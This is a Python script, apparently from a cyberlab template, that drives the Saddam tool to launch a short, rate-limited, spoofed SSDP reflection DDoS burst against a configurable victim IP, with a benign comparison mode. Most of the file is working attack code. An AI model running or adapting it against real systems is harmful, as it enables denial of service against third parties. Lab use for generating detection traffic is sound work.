#!/usr/bin/env python
"""Rate-limited Saddam driver for the cyberlab SSDP reflection template."""
from __future__ import print_function
import os
import socket
import sys
import tempfile
import threading
import time

SADDAM_DIR = os.environ.get("SADDAM_DIR", "/opt/saddam")
if SADDAM_DIR not in sys.path:
    sys.path.insert(0, SADDAM_DIR)
import Saddam  # noqa: E402

VICTIM_IP = os.environ.get("VICTIM_IP", "198.51.100.50")
REFLECTOR_IP = os.environ.get("REFLECTOR_IP", "198.51.100.51")
ATTACK_DURATION = min(float(os.environ.get("ATTACK_DURATION", "5")), 5.0)
ATTACK_INTERVAL = max(float(os.environ.get("ATTACK_INTERVAL", "0.1")), 0.1)
BENIGN_SECONDS = float(os.environ.get("BENIGN_SECONDS", "6"))


def _write_reflectors():
    fd, path = tempfile.mkstemp(prefix="ssdp-reflectors-", suffix=".txt")
    with os.fdopen(fd, "w") as f:
        f.write(REFLECTOR_IP + "\n")
    return path


def run_attack():
    """Run Saddam for one bounded burst of spoofed SSDP M-SEARCH requests."""
    state = {"first_send": None}
    original_send = Saddam.DDoS._DDoS__send

    def limited_send(self, sock, soldier, proto, payload):
        if state["first_send"] is None:
            state["first_send"] = time.time()
        original_send(self, sock, soldier, proto, payload)
        time.sleep(ATTACK_INTERVAL)

    Saddam.DDoS._DDoS__send = limited_send
    Saddam.files["ssdp"] = [_write_reflectors()]
    event = threading.Event()
    event.set()
    ddos = Saddam.DDoS(socket.gethostbyname(VICTIM_IP), 1, None, event)
    ddos.stress()

    deadline = time.time() + ATTACK_DURATION + 10
    while state["first_send"] is None and time.time() < deadline:
        time.sleep(0.05)
    if state["first_send"] is None:
        event.clear()
        print("Saddam sent no SSDP packet; check the reflector and lab addresses", file=sys.stderr)
        return 1
    while time.time() - state["first_send"] < ATTACK_DURATION:
        time.sleep(0.05)
    event.clear()

    deadline = time.time() + 5
    for thread in list(threading.enumerate()):
        if thread is not threading.currentThread():
            thread.join(max(0, deadline - time.time()))
    alive = [t.name for t in threading.enumerate() if t is not threading.currentThread() and t.is_alive()]
    if alive:
        print("Saddam threads did not stop: " + ", ".join(alive), file=sys.stderr)
        return 1
    print("Saddam SSDP attack complete: %d packet(s), capped at %.3g pps for %.3g s" %
          (Saddam.npackets, 1.0 / ATTACK_INTERVAL, ATTACK_DURATION))
    return 0


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "attack"
    if mode == "attack":
        return run_attack()
    if mode == "benign":
        print("benign mode: victim sends one ordinary SSDP discovery; generator stays idle")
        time.sleep(BENIGN_SECONDS)
        return 0
    print("unknown mode: " + mode, file=sys.stderr)
    return 2


if __name__ == "__main__":
    sys.exit(main())
